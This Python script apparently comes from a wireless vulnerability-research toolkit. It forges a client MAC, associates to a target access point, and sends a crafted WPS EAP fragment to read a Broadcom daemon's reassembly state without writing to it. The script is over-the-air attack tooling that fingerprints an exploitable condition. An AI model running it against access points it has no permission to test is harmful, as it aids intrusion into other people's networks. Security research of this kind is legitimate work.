#!/usr/bin/env python3
"""Read the daemon's reassembly state without writing anything.

process_sta_msg only reads the LF field when total_bytes_to_recv == 0, and a
first fragment that sets MF without LF is rejected with EAP_FAILURE in exactly
that case:

    if (apEapState->total_bytes_to_recv == 0) {
        if (!(wpsEapHdr->flags & EAP_WPS_FLAGS_LF)) return EAP_FAILURE;

So:
  EAP-Failure  -> total_bytes_to_recv is 0; total_received is not measured
  WSC_FRAG_ACK -> total_bytes_to_recv carries a stale nonzero value

The rejected frame is never copied, so a clean daemon stays clean. Deauth alone
is inconclusive because session and blacklist paths can also produce it.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from wifit3_wpsplinter import _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return (f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
    return "event"


async def await_event(transport, eap_id: int, wait: float):
    deadline = asyncio.get_running_loop().time() + wait
    fack_id = (eap_id + 1) & 0xFF
    while (remaining := deadline - asyncio.get_running_loop().time()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is None:
            continue
        if ev.eap.is_eap_failure and ev.eap.eap_id in (eap_id, fack_id):
            return ev
        if ev.eap.eap_code == M.EAP_REQUEST and ev.eap.eap_id == fack_id \
                and ev.eap.wsc_opcode == M.WSC_FRAG_ACK and not ev.eap.raw_wsc_attrs:
            return ev
    return None


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        _identity_id, wsc_id, early = await enter_wps(transport, send)
        if early is not None:
            print(f"[-] WPS ended early: {describe(early)}")
            return 1
        if wsc_id is None:
            print("[-] no WSC_START")
            return 1
        eap_id = wsc_id
        print(f"[*] WPS entered, eap id {eap_id}")

        # MF without LF: only reaches process_frag when total_bytes_to_recv != 0.
        await send(_wsc(eap_id, b"\x00" * args.payload, mf=True))
        ev = await await_event(transport, eap_id, args.wait)
        print(f"[=] probe: {describe(ev)}")
        if ev is None:
            print("[?] silence: daemon unresponsive or rejected without a frame")
            return 2
        if getattr(ev, "leave_frame", 0):
            print("[?] deauth/disassoc is inconclusive without EAP-Failure")
            return 2
        if ev.eap and ev.eap.eap_code == M.EAP_FAILURE:
            print("[=] state: total_bytes_to_recv=0; total_received is unmeasured")
            return 0
        if ev.eap and ev.eap.wsc_opcode == M.WSC_FRAG_ACK:
            print("[=] state: total_bytes_to_recv is nonzero; total_received is unmeasured")
            return 1
        print("[?] unexpected reply")
        return 2
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="", help="reuse a forged STA MAC across runs")
    parser.add_argument("--payload", type=int, default=12)
    parser.add_argument("--wait", type=float, default=4.0)
    args = parser.parse_args()
    if args.payload < 12:
        parser.error("--payload must be at least 12 bytes")
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
